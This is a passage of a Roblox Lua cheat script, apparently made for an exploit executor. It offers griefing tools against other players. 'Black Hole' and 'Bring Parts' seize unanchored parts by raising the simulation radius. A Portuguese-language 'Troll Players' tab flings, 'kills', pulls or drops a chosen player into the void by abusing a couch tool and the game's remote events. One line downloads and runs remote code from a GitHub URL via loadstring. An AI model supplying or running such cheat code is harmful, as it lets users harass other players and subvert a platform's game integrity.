            if x:IsA("BodyAngularVelocity") or x:IsA("BodyForce") or x:IsA("BodyGyro") or x:IsA("BodyPosition") or x:IsA("BodyThrust") or x:IsA("BodyVelocity") or x:IsA("RocketPropulsion") then

                x:Destroy()

            end

        end

        if v:FindFirstChild("Attachment") then

            v:FindFirstChild("Attachment"):Destroy()

        end

        if v:FindFirstChild("AlignPosition") then

            v:FindFirstChild("AlignPosition"):Destroy()

        end

        if v:FindFirstChild("Torque") then

            v:FindFirstChild("Torque"):Destroy()

        end

        v.CanCollide = false

        

        local Torque = Instance.new("Torque", v)

        Torque.Torque = Vector3.new(1000000, 1000000, 1000000)

        local AlignPosition = Instance.new("AlignPosition", v)

        local Attachment2 = Instance.new("Attachment", v)

        Torque.Attachment0 = Attachment2

        AlignPosition.MaxForce = math.huge

        AlignPosition.MaxVelocity = math.huge

        AlignPosition.Responsiveness = 500

        AlignPosition.Attachment0 = Attachment2

        AlignPosition.Attachment1 = Attachment1

    end

end



local function toggleBlackHole()

    blackHoleActive = not blackHoleActive

    if blackHoleActive then

        for _, v in next, Workspace:GetDescendants() do

            ForcePart(v)

        end



        Workspace.DescendantAdded:Connect(function(v)

            if blackHoleActive then

                ForcePart(v)

            end

        end)



        spawn(function()

            while blackHoleActive and RunService.RenderStepped:Wait() do

                angle = angle + math.rad(2)



                local offsetX = math.cos(angle) * radius

                local offsetZ = math.sin(angle) * radius



                Attachment1.WorldCFrame = humanoidRootPart.CFrame * CFrame.new(offsetX, 0, offsetZ)

            end

        end)

    else

        Attachment1.WorldCFrame = CFrame.new(0, -1000, 0)

    end

end



LocalPlayer.CharacterAdded:Connect(function()

    humanoidRootPart, Attachment1 = setupPlayer()

    if blackHoleActive then

        toggleBlackHole()

    end

end)



local library = loadstring(game:HttpGet("https://raw.githubusercontent.com/miroeramaa/TurtleLib/main/TurtleUiLib.lua"))()

local window = library:Window("Black Hole")



window:Slider("Radius Black Hole",1,100,10, function(Value)

   radius = Value

end)



window:Toggle("Toggle Black Hole", true, function(Value)

       if Value then

            toggleBlackHole()

        else

            blackHoleActive = false

        end

end)



spawn(function()

    while true do

        RunService.RenderStepped:Wait()

        if blackHoleActive then

            angle = angle + math.rad(angleSpeed)

        end

    end

end)


toggleBlackHole()

    end

})


TrollTab:AddButton({

    Name = "Bring Parts",

    Description = "To use, approach the Selected Player",

    Callback = function()

local Gui = Instance.new("ScreenGui")

local Main = Instance.new("Frame")

local Box = Instance.new("TextBox")

local UITextSizeConstraint = Instance.new("UITextSizeConstraint")

local Label = Instance.new("TextLabel")

local UITextSizeConstraint_2 = Instance.new("UITextSizeConstraint")

local Button = Instance.new("TextButton")

local UITextSizeConstraint_3 = Instance.new("UITextSizeConstraint")



Gui.Name = "Gui"

Gui.Parent = gethui()

Gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling



Main.Name = "Main"

Main.Parent = Gui

Main.BackgroundColor3 = Color3.fromRGB(75, 75, 75)

Main.BorderColor3 = Color3.fromRGB(0, 0, 0)

Main.BorderSizePixel = 0

Main.Position = UDim2.new(0.335954279, 0, 0.542361975, 0)

Main.Size = UDim2.new(0.240350261, 0, 0.166880623, 0)

Main.Active = true

Main.Draggable = true



Box.Name = "Box"

Box.Parent = Main

Box.BackgroundColor3 = Color3.fromRGB(95, 95, 95)

Box.BorderColor3 = Color3.fromRGB(0, 0, 0)

Box.BorderSizePixel = 0

Box.Position = UDim2.new(0.0980926454, 0, 0.218712583, 0)

Box.Size = UDim2.new(0.801089942, 0, 0.364963502, 0)

Box.FontFace = Font.new("rbxasset://fonts/families/SourceSansSemibold.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)

Box.PlaceholderText = "Player Name..."

Box.Text = ""

Box.TextColor3 = Color3.fromRGB(255, 255, 255)

Box.TextScaled = true

Box.TextSize = 31.000

Box.TextWrapped = true



UITextSizeConstraint.Parent = Box

UITextSizeConstraint.MaxTextSize = 31



Label.Name = "Label"

Label.Parent = Main

Label.BackgroundColor3 = Color3.fromRGB(95, 95, 95)

Label.BorderColor3 = Color3.fromRGB(0, 0, 0)

Label.BorderSizePixel = 0

Label.Size = UDim2.new(1, 0, 0.160583943, 0)

Label.FontFace = Font.new("rbxasset://fonts/families/Nunito.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)

Label.Text = "Bring Parts"

Label.TextColor3 = Color3.fromRGB(255, 255, 255)

Label.TextScaled = true

Label.TextSize = 14.000

Label.TextWrapped = true



UITextSizeConstraint_2.Parent = Label

UITextSizeConstraint_2.MaxTextSize = 21



Button.Name = "Button"

Button.Parent = Main

Button.BackgroundColor3 = Color3.fromRGB(95, 95, 95)

Button.BorderColor3 = Color3.fromRGB(0, 0, 0)

Button.BorderSizePixel = 0

Button.Position = UDim2.new(0.183284417, 0, 0.656760991, 0)

Button.Size = UDim2.new(0.629427791, 0, 0.277372271, 0)

Button.Font = Enum.Font.Nunito

Button.Text = "Bring Parts (Off)"

Button.TextColor3 = Color3.fromRGB(255, 255, 255)

Button.TextScaled = true

Button.TextSize = 28.000

Button.TextWrapped = true



UITextSizeConstraint_3.Parent = Button

UITextSizeConstraint_3.MaxTextSize = 28



local Players = game:GetService("Players")

local RunService = game:GetService("RunService")

local LocalPlayer = Players.LocalPlayer

local UserInputService = game:GetService("UserInputService")

local Workspace = game:GetService("Workspace")



local character

local humanoidRootPart



mainStatus = true

UserInputService.InputBegan:Connect(function(input, gameProcessedEvent)

    if input.KeyCode == Enum.KeyCode.RightControl and not gameProcessedEvent then

        mainStatus = not mainStatus

        Main.Visible = mainStatus

    end

end)


local Folder = Instance.new("Folder", Workspace)

local Part = Instance.new("Part", Folder)

local Attachment1 = Instance.new("Attachment", Part)

Part.Anchored = true

Part.CanCollide = false

Part.Transparency = 1



if not getgenv().Network then

    getgenv().Network = {

        BaseParts = {},

        Velocity = Vector3.new(14.46262424, 14.46262424, 14.46262424)

    }



    Network.RetainPart = function(Part)

        if Part:IsA("BasePart") and Part:IsDescendantOf(Workspace) then

            table.insert(Network.BaseParts, Part)

            Part.CustomPhysicalProperties = PhysicalProperties.new(0, 0, 0, 0, 0)

            Part.CanCollide = false

        end

    end



    local function EnablePartControl()

        LocalPlayer.ReplicationFocus = Workspace

        RunService.Heartbeat:Connect(function()

            sethiddenproperty(LocalPlayer, "SimulationRadius", math.huge)

            for _, Part in pairs(Network.BaseParts) do

                if Part:IsDescendantOf(Workspace) then

                    Part.Velocity = Network.Velocity

                end

            end

        end)

    end


EnablePartControl()

end



local function ForcePart(v)

    if v:IsA("BasePart") and not v.Anchored and not v.Parent:FindFirstChildOfClass("Humanoid") and not v.Parent:FindFirstChild("Head") and v.Name ~= "Handle" then

        for _, x in ipairs(v:GetChildren()) do

            if x:IsA("BodyMover") or x:IsA("RocketPropulsion") then

                x:Destroy()

            end

        end

        if v:FindFirstChild("Attachment") then

            v:FindFirstChild("Attachment"):Destroy()

        end

        if v:FindFirstChild("AlignPosition") then

            v:FindFirstChild("AlignPosition"):Destroy()

        end

        if v:FindFirstChild("Torque") then

            v:FindFirstChild("Torque"):Destroy()

        end

        v.CanCollide = false

        local Torque = Instance.new("Torque", v)

        Torque.Torque = Vector3.new(100000, 100000, 100000)

        local AlignPosition = Instance.new("AlignPosition", v)

        local Attachment2 = Instance.new("Attachment", v)

        Torque.Attachment0 = Attachment2

        AlignPosition.MaxForce = math.huge

        AlignPosition.MaxVelocity = math.huge

        AlignPosition.Responsiveness = 200

        AlignPosition.Attachment0 = Attachment2

        AlignPosition.Attachment1 = Attachment1

    end

end



local blackHoleActive = false

local DescendantAddedConnection



local function toggleBlackHole()

    blackHoleActive = not blackHoleActive

    if blackHoleActive then

        Button.Text = "Bring Parts (On)"

        for _, v in ipairs(Workspace:GetDescendants()) do

            ForcePart(v)

        end



        DescendantAddedConnection = Workspace.DescendantAdded:Connect(function(v)

            if blackHoleActive then

                ForcePart(v)

            end

        end)



        spawn(function()

            while blackHoleActive and RunService.RenderStepped:Wait() do

                Attachment1.WorldCFrame = humanoidRootPart.CFrame

            end

        end)

    else

        Button.Text = "Bring Parts (Off)"

        if DescendantAddedConnection then

            DescendantAddedConnection:Disconnect()

        end

    end

end



local function getPlayer(name)

    local lowerName = string.lower(name)

    for _, p in pairs(Players:GetPlayers()) do

        local lowerPlayer = string.lower(p.Name)

        if string.find(lowerPlayer, lowerName) then

            return p

        elseif string.find(string.lower(p.DisplayName), lowerName) then

            return p

        end

    end

end



local player = nil



local function VDOYZQL_fake_script() 

    local script = Instance.new('Script', Box)



    script.Parent.FocusLost:Connect(function(enterPressed)

        if enterPressed then

            player = getPlayer(Box.Text)

            if player then

                Box.Text = player.Name

            else

            end

        end

    end)

end

coroutine.wrap(VDOYZQL_fake_script)()

local function JUBNQKI_fake_script()

    local script = Instance.new('Script', Button)



    script.Parent.MouseButton1Click:Connect(function()

        if player then

            character = player.Character or player.CharacterAdded:Wait()

            humanoidRootPart = character:WaitForChild("HumanoidRootPart")

            toggleBlackHole()

        else

        end

    end)

end

coroutine.wrap(JUBNQKI_fake_script)()

    end

})


-- ===== Troll Players (Chaos Hub) =====
do
local v2 = Window
local ok, err = pcall(function()
	local v126 = v2:MakeTab({
		Title = "Troll Players",
		Icon = "rbxassetid://131153193945220 "
	})

	if game:GetService("ReplicatedStorage"):FindFirstChild("RE") then
		game:GetService("ReplicatedStorage").RE:FindFirstChild("1Gu1n")
	end

	local Players2 = game:GetService("Players")
	local LocalPlayer = Players2.LocalPlayer
	local ReplicatedStorage = game:GetService("ReplicatedStorage")
	local VirtualInputManager = game:GetService("VirtualInputManager")
	local RunService = game:GetService("RunService")
	local u132

	getgenv().Target = nil

	local Character = LocalPlayer.Character
	local Humanoid = Character and Character:WaitForChild("Humanoid")
	local HumanoidRootPart = Character and Character:WaitForChild("HumanoidRootPart")

	local function v136()
		local Character2 = LocalPlayer.Character

		if Character2 then
			local ChaosCouch = Character2:FindFirstChild("Chaos.Couch") or LocalPlayer.Backpack:FindFirstChild("Chaos.Couch")

			if ChaosCouch then
				ChaosCouch:Destroy()
			end
		end

		ReplicatedStorage:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer("ClearAllTools")
	end

	LocalPlayer.CharacterAdded:Connect(function(character)
		Character = character
		Humanoid = character:WaitForChild("Humanoid")
		HumanoidRootPart = character:WaitForChild("HumanoidRootPart")
		v136()
		Humanoid.Died:Connect(function()
			v136()
		end)
	end)

	if Humanoid then
		Humanoid.Died:Connect(function()
			v136()
		end)
	end

	local function v139()
		if not u132 then
			warn("Erro: Nenhum jogador selecionado")

			return
		end

		local v140 = Players2:FindFirstChild(u132)

		if not v140 or not v140.Character then
			warn("Erro: Jogador alvo não encontrado ou sem personagem")

			return
		end

		local Character2 = LocalPlayer.Character

		if not Character2 then
			warn("Erro: Personagem do jogador local não encontrado")

			return
		end

		local Humanoid2 = Character2:FindFirstChildOfClass("Humanoid")
		local HumanoidRootPart2 = Character2:FindFirstChild("HumanoidRootPart")
		local HumanoidRootPart3 = v140.Character and v140.Character:FindFirstChild("HumanoidRootPart")

		if not Humanoid2 or not HumanoidRootPart2 or not HumanoidRootPart3 then
			warn("Erro: Componentes necessários não encontrados")

			return
		end

		local Position = HumanoidRootPart2.Position
		local vector3 = Vector3.new(145.51, -350.09, 21.58)

		ReplicatedStorage:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer("ClearAllTools")
		task.wait(0.2)
		ReplicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer("PickingTools", "Couch")
		task.wait(0.3)

		local Couch = LocalPlayer.Backpack:FindFirstChild("Couch")

		if Couch then
			Couch.Parent = Character2
		end

		task.wait(0.1)
		VirtualInputManager:SendKeyEvent(true, Enum.KeyCode.F, false, game)
		task.wait(0.1)
		Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
		Humanoid2.PlatformStand = false
		workspace.CurrentCamera.CameraSubject = v140.Character:FindFirstChild("Head") or HumanoidRootPart3

		local BodyPosition = Instance.new("BodyPosition")

		BodyPosition.Name = "BringPosition"
		BodyPosition.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
		BodyPosition.D = 10
		BodyPosition.P = 30000
		BodyPosition.Position = HumanoidRootPart2.Position
		BodyPosition.Parent = HumanoidRootPart3
		task.spawn(function()
			local n4 = 0
			local now = tick()

			while tick() - now < 5 and v140 and v140.Character do
				if v140.Character:FindFirstChildOfClass("Humanoid") then
					local Humanoid3 = v140.Character:FindFirstChildOfClass("Humanoid")

					if Humanoid3 and not Humanoid3.Sit then
						local HumanoidRootPart4 = v140.Character.HumanoidRootPart

						n4 += 50
						HumanoidRootPart2.CFrame = CFrame.new(HumanoidRootPart4.Position + HumanoidRootPart4.Velocity / 1.5 + Vector3.new(0, 2, 0)) * CFrame.Angles(math.rad(n4), 0, 0)
						BodyPosition.Position = HumanoidRootPart2.Position + Vector3.new(2, 0, 0)
						task.wait()

						continue
					end
				end

				break
			end

			BodyPosition:Destroy()
			Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
			Humanoid2.PlatformStand = false
			workspace.CurrentCamera.CameraSubject = Humanoid2

			for _, descendant in pairs(Character2:GetDescendants()) do
				if descendant:IsA("BasePart") then
					descendant.Velocity = Vector3.zero
					descendant.RotVelocity = Vector3.zero
				end
			end

			task.wait(0.1)
			HumanoidRootPart2.CFrame = CFrame.new(vector3)
			task.wait(0.3)

			local Couch2 = Character2:FindFirstChild("Couch")

			if Couch2 then
				Couch2.Parent = LocalPlayer.Backpack
			end

			task.wait(0.01)
			ReplicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer("PickingTools", "Couch")
			task.wait(0.2)
			HumanoidRootPart2.CFrame = CFrame.new(Position)
		end)
	end
	local function v156()
		if not u132 then
			warn("Erro: Nenhum jogador selecionado")

			return
		end

		local v157 = Players2:FindFirstChild(u132)

		if not v157 or not v157.Character then
			warn("Erro: Jogador alvo não encontrado ou sem personagem")

			return
		end

		local Character2 = LocalPlayer.Character

		if not Character2 then
			warn("Erro: Personagem do jogador local não encontrado")

			return
		end

		local Humanoid2 = Character2:FindFirstChildOfClass("Humanoid")
		local HumanoidRootPart2 = Character2:FindFirstChild("HumanoidRootPart")
		local HumanoidRootPart3 = v157.Character and v157.Character:FindFirstChild("HumanoidRootPart")

		if not Humanoid2 or not HumanoidRootPart2 or not HumanoidRootPart3 then
			warn("Erro: Componentes necessários não encontrados")

			return
		end

		local Position = HumanoidRootPart2.Position

		ReplicatedStorage:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer("ClearAllTools")
		task.wait(0.2)
		ReplicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer("PickingTools", "Couch")
		task.wait(0.3)

		local Couch = LocalPlayer.Backpack:FindFirstChild("Couch")

		if Couch then
			Couch.Parent = Character2
		end

		task.wait(0.1)
		VirtualInputManager:SendKeyEvent(true, Enum.KeyCode.F, false, game)
		task.wait(0.1)
		Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
		Humanoid2.PlatformStand = false
		workspace.CurrentCamera.CameraSubject = v157.Character:FindFirstChild("Head") or HumanoidRootPart3

		local BodyPosition = Instance.new("BodyPosition")

		BodyPosition.Name = "BringPosition"
		BodyPosition.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
		BodyPosition.D = 10
		BodyPosition.P = 30000
		BodyPosition.Position = HumanoidRootPart2.Position
		BodyPosition.Parent = HumanoidRootPart3
		task.spawn(function()
			local n5 = 0
			local now = tick()

			while tick() - now < 5 and v157 and v157.Character do
				if v157.Character:FindFirstChildOfClass("Humanoid") then
					local Humanoid3 = v157.Character:FindFirstChildOfClass("Humanoid")

					if Humanoid3 and not Humanoid3.Sit then
						local HumanoidRootPart4 = v157.Character.HumanoidRootPart

						n5 += 50
						HumanoidRootPart2.CFrame = CFrame.new(HumanoidRootPart4.Position + HumanoidRootPart4.Velocity / 1.5 + Vector3.new(0, 2, 0)) * CFrame.Angles(math.rad(n5), 0, 0)
						BodyPosition.Position = HumanoidRootPart2.Position + Vector3.new(2, 0, 0)
						task.wait()

						continue
					end
				end

				break
			end

			BodyPosition:Destroy()
			Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
			Humanoid2.PlatformStand = false
			workspace.CurrentCamera.CameraSubject = Humanoid2

			for _, descendant in pairs(Character2:GetDescendants()) do
				if descendant:IsA("BasePart") then
					descendant.Velocity = Vector3.zero
					descendant.RotVelocity = Vector3.zero
				end
			end

			task.wait(0.1)
			HumanoidRootPart2.Anchored = true
			HumanoidRootPart2.CFrame = CFrame.new(Position)
			task.wait(0.001)
			HumanoidRootPart2.Anchored = false
			task.wait(0.7)

			local Couch2 = Character2:FindFirstChild("Couch")

			if Couch2 then
				Couch2.Parent = LocalPlayer.Backpack
			end

			task.wait(0.001)
			ReplicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer("PickingTools", "Couch")
		end)
	end
	local function v172()
		local v173 = Players2:FindFirstChild(getgenv().Target)

		if not v173 then
			warn("Erro: Nenhum jogador alvo selecionado")

			return
		end

		if v173.Character then
			if v173.Character:FindFirstChild("HumanoidRootPart") then
				ReplicatedStorage.RE["1Clea1rTool1s"]:FireServer(unpack({ "ClearAllTools" }))
				ReplicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer(unpack({
					"PickingTools",
					"Couch"
				}))

				local Couch = LocalPlayer.Backpack:WaitForChild("Couch", 2)

				if not Couch then
					warn("Erro: Sofá não encontrado no Backpack")

					return
				end

				Couch.Name = "Chaos.Couch"

				local Seat1 = Couch:FindFirstChild("Seat1")
				local Seat2 = Couch:FindFirstChild("Seat2")
				local Handle = Couch:FindFirstChild("Handle")

				if not Seat1 or not Seat2 or not Handle then
					warn("Erro: Componentes do sofá não encontrados")

					return
				end

				Seat1.Disabled = true
				Seat2.Disabled = true
				Handle.Name = "Handle "
				Couch.Parent = LocalPlayer.Character

				local BodyVelocity = Instance.new("BodyVelocity", Seat1)

				BodyVelocity.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
				BodyVelocity.P = 1250
				BodyVelocity.Velocity = Vector3.new(0, 0, 0)
				BodyVelocity.Name = "#mOVOOEPF$#@F$#GERE..>V<<<<EW<V<<W"

				repeat
					for i = 1, 35 do
						local t11 = {
							x = 0,
							y = 0,
							z = 0
						}
						local HumanoidRootPart2 = v173.Character and v173.Character.HumanoidRootPart

						if not HumanoidRootPart2 then
							break
						end

						t11.x = HumanoidRootPart2.Position.X + HumanoidRootPart2.Velocity.X / 2
						t11.y = HumanoidRootPart2.Position.Y + HumanoidRootPart2.Velocity.Y / 2
						t11.z = HumanoidRootPart2.Position.Z + HumanoidRootPart2.Velocity.Z / 2
						Seat1.CFrame = CFrame.new(Vector3.new(t11.x, t11.y, t11.z)) * CFrame.new(-2, 2, 0)
						task.wait()
					end

					BodyVelocity:Destroy()
					Couch.Parent = LocalPlayer.Backpack
					task.wait()
					Couch:FindFirstChild("Handle ").Name = "Handle"
					task.wait(0.2)
					Couch.Parent = LocalPlayer.Character
					task.wait()
					Couch.Parent = LocalPlayer.Backpack
					Couch.Handle.Name = "Handle "
					task.wait(0.2)
					Couch.Parent = LocalPlayer.Character
					BodyVelocity = Instance.new("BodyVelocity", Seat1)
					BodyVelocity.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
					BodyVelocity.P = 1250
					BodyVelocity.Velocity = Vector3.new(0, 0, 0)
					BodyVelocity.Name = "#mOVOOEPF$#@F$#GERE..>V<<<<EW<V<<W"
				until v173.Character and v173.Character.Humanoid and v173.Character.Humanoid.Sit == true

				task.wait()
				BodyVelocity:Destroy()
				Couch.Parent = LocalPlayer.Backpack
				task.wait()
				Couch:FindFirstChild("Handle ").Name = "Handle"
				task.wait(0.3)
				Couch.Parent = LocalPlayer.Character
				task.wait(0.3)
				Couch.Grip = CFrame.new(Vector3.new(0, 0, 0))
				task.wait(0.3)
				ReplicatedStorage.RE["1Clea1rTool1s"]:FireServer("ClearAllTools")

				return
			end
		end

		warn("Erro: Jogador alvo sem personagem ou HumanoidRootPart")
	end
	local function v182()
		local Character2 = LocalPlayer.Character
		local HumanoidRootPart2 = Character2 and Character2:FindFirstChild("HumanoidRootPart")

		if not HumanoidRootPart2 then
			warn("Erro: HumanoidRootPart do jogador local não encontrado")

			return
		end

		local CFrame_ = HumanoidRootPart2.CFrame

		local function v186()
			local Vehicles = game.Workspace:FindFirstChild("Vehicles")

			if Vehicles then
				return Vehicles:FindFirstChild(LocalPlayer.Name .. "Car")
			end

			return nil
		end

		local v188 = v186()

		if not v188 then
			HumanoidRootPart2.CFrame = CFrame.new(1118.81, 75.998, -1138.61)
			task.wait(0.5)

			local RE = ReplicatedStorage:FindFirstChild("RE")

			if RE and RE:FindFirstChild("1Ca1r") then
				RE["1Ca1r"]:FireServer("PickingCar", "SchoolBus")
			end

			task.wait(1)
			v188 = v186()
		end

		if v188 then
			local VehicleSeat = v188:FindFirstChild("Body") and v188.Body:FindFirstChild("VehicleSeat")

			if VehicleSeat and Character2:FindFirstChildOfClass("Humanoid") and not Character2.Humanoid.Sit then
				while true do
					HumanoidRootPart2.CFrame = VehicleSeat.CFrame * CFrame.new(0, 2, 0)
					task.wait()

					if Character2.Humanoid.Sit then
						break
					elseif not v188.Parent then
						break
					end
				end

				if Character2.Humanoid.Sit or not v188.Parent then
					for _, child in pairs(v188.Body:GetChildren()) do
						if child:IsA("Seat") then
							child.CanTouch = false
						end
					end
				end
			end
		end

		spawn(function()
			while true do
				if not u132 then
					RunService.RenderStepped:Wait()

					continue
				end

				local v193 = Players2:FindFirstChild(u132)

				if not v193 or not v193.Character then
					RunService.RenderStepped:Wait()

					continue
				end

				if not v193.Character:FindFirstChild("HumanoidRootPart") then
					RunService.RenderStepped:Wait()

					continue
				end

				local Humanoid2 = v193.Character:FindFirstChildOfClass("Humanoid")

				if Humanoid2 and Humanoid2.Sit then
					break
				end

				local HumanoidRootPart3 = v193.Character.HumanoidRootPart
				local v196 = tick() * 35

				v188:SetPrimaryPartCFrame(HumanoidRootPart3.CFrame * CFrame.new(math.sin(v196) * 4, 0, math.cos(v196) * 20))
				RunService.RenderStepped:Wait()
			end

			if Character2.Humanoid then
				v188:SetPrimaryPartCFrame(CFrame.new(Vector3.new(9999, -450, 9999)))
				print("Jogador sentou, levando ônibus para o void!")
				task.wait(0.2)

				local function v197()
					local Humanoid2 = Character2 and Character2:FindFirstChildWhichIsA("Humanoid")

					if Humanoid2 then
						Humanoid2:ChangeState(Enum.HumanoidStateType.Jumping)
					end
				end

				v197()
				print("Simulando pulo!")
				task.wait(0.5)
				HumanoidRootPart2.CFrame = CFrame_
				print("Player voltou para a posição inicial.")
			end
		end)
	end
	local function v199()
		local v200 = Players2:FindFirstChild(getgenv().Target)

		if not v200 then
			warn("Erro: Nenhum jogador alvo selecionado")

			return
		end

		if v200.Character then
			if v200.Character:FindFirstChild("HumanoidRootPart") then
				ReplicatedStorage.RE["1Clea1rTool1s"]:FireServer(unpack({ "ClearAllTools" }))
				ReplicatedStorage.RE:FindFirstChild("1Too1l"):InvokeServer(unpack({
					"PickingTools",
					"Couch"
				}))

				local Couch = LocalPlayer.Backpack:WaitForChild("Couch", 2)

				if not Couch then
					warn("Erro: Sofá não encontrado no Backpack")

					return
				end

				Couch.Name = "Chaos.Couch"

				local Seat1 = Couch:FindFirstChild("Seat1")
				local Seat2 = Couch:FindFirstChild("Seat2")
				local Handle = Couch:FindFirstChild("Handle")

				if not Seat1 or not Seat2 or not Handle then
					warn("Erro: Componentes do sofá não encontrados")

					return
				end

				Seat1.Disabled = true
				Seat2.Disabled = true
				Handle.Name = "Handle "
				Couch.Parent = LocalPlayer.Character

				local BodyVelocity = Instance.new("BodyVelocity", Seat1)

				BodyVelocity.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
				BodyVelocity.P = 1250
				BodyVelocity.Velocity = Vector3.new(0, 0, 0)
				BodyVelocity.Name = "#mOVOOEPF$#@F$#GERE..>V<<<<EW<V<<W"

				repeat
					for i = 1, 35 do
						local t12 = {
							x = 0,
							y = 0,
							z = 0
						}
						local HumanoidRootPart2 = v200.Character and v200.Character.HumanoidRootPart

						if not HumanoidRootPart2 then
							break
						end

						t12.x = HumanoidRootPart2.Position.X + HumanoidRootPart2.Velocity.X / 2
						t12.y = HumanoidRootPart2.Position.Y + HumanoidRootPart2.Velocity.Y / 2
						t12.z = HumanoidRootPart2.Position.Z + HumanoidRootPart2.Velocity.Z / 2
						Seat1.CFrame = CFrame.new(Vector3.new(t12.x, t12.y, t12.z)) * CFrame.new(-2, 2, 0)
						task.wait()
					end

					BodyVelocity:Destroy()
					Couch.Parent = LocalPlayer.Backpack
					task.wait()
					Couch:FindFirstChild("Handle ").Name = "Handle"
					task.wait(0.2)
					Couch.Parent = LocalPlayer.Character
					task.wait()
					Couch.Parent = LocalPlayer.Backpack
					Couch.Handle.Name = "Handle "
					task.wait(0.2)
					Couch.Parent = LocalPlayer.Character
					BodyVelocity = Instance.new("BodyVelocity", Seat1)
					BodyVelocity.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
					BodyVelocity.P = 1250
					BodyVelocity.Velocity = Vector3.new(0, 0, 0)
					BodyVelocity.Name = "#mOVOOEPF$#@F$#GERE..>V<<<<EW<V<<W"
				until v200.Character and v200.Character.Humanoid and v200.Character.Humanoid.Sit == true

				task.wait()
				Couch.Parent = LocalPlayer.Backpack
				Seat1.CFrame = CFrame.new(Vector3.new(9999, -450, 9999))
				Seat2.CFrame = CFrame.new(Vector3.new(9999, -450, 9999))
				Couch.Parent = LocalPlayer.Character
				task.wait(0.1)
				Couch.Parent = LocalPlayer.Backpack
				task.wait(2)

				local MOVOOEPFFGEREVEWVW = Seat1:FindFirstChild("#mOVOOEPF$#@F$#GERE..>V<<<<EW<V<<W")

				if MOVOOEPFFGEREVEWVW then
					MOVOOEPFFGEREVEWVW:Destroy()
				end

				ReplicatedStorage.RE["1Clea1rTool1s"]:FireServer("ClearAllTools")

				return
			end
		end

		warn("Erro: Jogador alvo sem personagem ou HumanoidRootPart")
	end

	v126:AddSection({
		Name = "Troll Player"
	})

	local function v210()
		local players = Players2:GetPlayers()
		local t13 = {}

		for _, player in ipairs(players) do
			if player ~= LocalPlayer then
				table.insert(t13, player.Name)
			end
		end

		return t13
	end

	local v215 = v126:AddDropdown({
		Name = "Selecionar Jogador",
		Options = v210(),
		Default = "",
		Callback = function(p18)
			u132 = p18
			getgenv().Target = p18
			print("Jogador selecionado: " .. tostring(p18))
		end
	})

	v126:AddButton({
		Name = "Atualizar Player List",
		Callback = function()
			local players = Players2:GetPlayers()
			local t14 = {}

			if not v215 then
				print("Erro: Dropdown não encontrado ou nenhum jogador disponível.")

				return
			end

			if #players > 0 then
				for _, player in ipairs(players) do
					if player.Name ~= LocalPlayer.Name then
						table.insert(t14, player.Name)
					end
				end

				v215:Set(t14)
				print("Lista de jogadores atualizada: ", table.concat(t14, ", "))

				if u132 and not Players2:FindFirstChild(u132) then
					u132 = nil
					getgenv().Target = nil
					v215:SetValue("...")
					print("Seleção resetada, jogador não está mais no servidor.")
				end
			else
				print("Erro: Dropdown não encontrado ou nenhum jogador disponível.")
			end
		end
	})
	v126:AddButton({
		Name = "Teleportar até o Player",
		Callback = function()
			if not u132 or not Players2:FindFirstChild(u132) then
				print("Erro: Player não selecionado ou não existe")

				return
			end

			local Character2 = LocalPlayer.Character
			local HumanoidRootPart2 = Character2 and Character2:FindFirstChild("HumanoidRootPart")

			if not HumanoidRootPart2 then
				warn("Erro: HumanoidRootPart do jogador local não encontrado")

				return
			end

			local v222 = Players2:FindFirstChild(u132)

			if v222 and v222.Character then
				if v222.Character:FindFirstChild("HumanoidRootPart") then
					HumanoidRootPart2.CFrame = v222.Character.HumanoidRootPart.CFrame
				else
					print("Erro: Player alvo não encontrado ou sem HumanoidRootPart")
				end
			else
				print("Erro: Player alvo não encontrado ou sem HumanoidRootPart")

				return
			end
		end
	})
	v126:AddToggle({
		Name = "Spectar Player",
		Default = false,
		Callback = function(p19)
			local function v223()
				if p19 then
					local v224 = Players2:FindFirstChild(u132)

					if v224 and v224.Character then
						local Humanoid2 = v224.Character:FindFirstChild("Humanoid")

						if Humanoid2 then
							workspace.CurrentCamera.CameraSubject = Humanoid2
						end
					end
				elseif LocalPlayer.Character then
					local Humanoid2 = LocalPlayer.Character:FindFirstChild("Humanoid")

					if Humanoid2 then
						workspace.CurrentCamera.CameraSubject = Humanoid2
					end
				end
			end

			if p19 then
				if not getgenv().CameraConnection then
					getgenv().CameraConnection = RunService.Heartbeat:Connect(v223)
				end
			else
				if getgenv().CameraConnection then
					getgenv().CameraConnection:Disconnect()
					getgenv().CameraConnection = nil
				end

				v223()
			end
		end
	})
	v126:AddSection({
		Name = "Couch"
	})
	v126:AddButton({
		Name = "Kill Player",
		Callback = v139
	})
	v126:AddButton({
		Name = "Puxar Player",
		Callback = v156
	})

	local function v416(p40)
		local Players3 = setmetatable({}, {
			__index = function(p41, p42)
				return game:GetService(p42)
			end
		}).Players
		local LocalPlayer2 = Players3.LocalPlayer
		local Vehicles = workspace:WaitForChild("Vehicles")
		local cFrame = CFrame.new(-1173, 76, -1192)
		local v421 = game:GetService("ReplicatedStorage"):WaitForChild("RE"):WaitForChild("1Ca1r")
		local v422 = Players3:FindFirstChild(p40)

		if v422 then
			if v422.Character then
				local function v423()
					local v424 = workspace.Vehicles:FindFirstChild(LocalPlayer2.Name .. "Car")

					v421:FireServer("DeleteAllVehicles")

					if not v424 or v424:GetAttribute("vehicleName") ~= "Semi" then
						local Character2 = LocalPlayer2.Character or LocalPlayer2.CharacterAdded:Wait()

						Character2:GetPivot()
						Character2:PivotTo(cFrame)
